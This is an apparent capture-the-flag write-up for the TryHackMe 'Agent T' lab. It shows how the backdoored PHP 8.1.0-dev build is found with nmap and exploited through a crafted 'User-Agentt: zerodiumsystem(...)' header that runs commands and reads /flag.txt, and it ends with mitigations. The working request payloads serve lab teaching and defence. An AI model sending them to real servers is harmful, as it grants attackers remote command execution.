# PHP 8.1.0-dev Backdoor Remote Code Execution

- **Lab Context:** TryHackMe — *Agent T*
- **Category:** Web Exploitation & Remote Code Execution
- **Target Service:** HTTP (`<TARGET_IP>:80`)

## Overview

Scanning the target machine with `nmap` showed a single open web port running `PHP 8.1.0-dev`. Checking that specific version revealed a known backdoor introduced during a March 2021 supply chain attack. Sending a crafted `User-Agentt` header through Burp Suite Repeater made it possible to run system commands on the server and read `/flag.txt` directly.

## Tools Used

- `nmap` — port scanning and service version detection
- `Burp Suite` (`Repeater`) — crafting and sending custom HTTP requests

## Technical Walkthrough

### 1. Port Scan & Service Enumeration

A full-port `nmap` scan with default scripts and version detection was run against the target:

```bash
sudo nmap -sCV -p- <TARGET_IP>
```

Only port `80` was open:

```text
PORT   STATE SERVICE VERSION
80/tcp open  http    PHP cli server 5.5 or later (PHP 8.1.0-dev)
|_http-title: Admin Dashboard
```

The scan output also showed the response header `X-Powered-By: PHP/8.1.0-dev`. Looking up this exact development build revealed that in March 2021 malicious code was injected into the official PHP repository before being caught and removed.

### 2. How the `PHP 8.1.0-dev` Backdoor Works

Any server running that compromised `PHP 8.1.0-dev` build includes a hidden backdoor triggered by a specific HTTP header:

- **Trigger header:** When PHP receives a header named `User-Agentt` (spelled with a double `t`) whose value starts with `zerodiumsystem(`, it executes whatever command is passed inside the parentheses on the server.
- **Where the output appears:** Because the backdoor runs before the web page finishes loading, the output of the command appears right at the top of the HTTP response body, above the dashboard HTML.

### 3. Testing Command Execution with Burp Suite Repeater

Instead of using the browser, a manual `GET` request was sent in **Burp Suite Repeater** with the `User-Agentt` header added:

```http
GET / HTTP/1.1
Host: <TARGET_IP>
User-Agentt: zerodiumsystem('ls');
```

The server returned a directory listing at the top of the response body, confirming that commands were executing on the host.

### 4. Finding & Reading the Flag

To search the filesystem for any flag-related files, `find` and `grep` were combined inside the payload (switching to double quotes around the command):

```http
GET / HTTP/1.1
Host: <TARGET_IP>
User-Agentt: zerodiumsystem("find / | grep flag");
```

The response returned two matches, with the clearest path being `/flag.txt`. Because the PHP development server was already running as `root`, no privilege escalation was needed and `/flag.txt` could be read straight away:

```http
GET / HTTP/1.1
Host: <TARGET_IP>
User-Agentt: zerodiumsystem("cat /flag.txt");
```

The flag (`<REDACTED>`) appeared at the top of the response body, completing the challenge.

## Mitigation

- **Never deploy development builds in production:** Only use official, stable PHP releases from trusted package repositories instead of `-dev` builds.
- **Hide server version headers:** Set `expose_php = Off` in `php.ini` so responses do not advertise exact PHP versions via `X-Powered-By`.
- **Avoid running web servers as `root`:** Run web services under a restricted user account (such as `www-data`) so a web vulnerability does not immediately grant full access to the entire system.
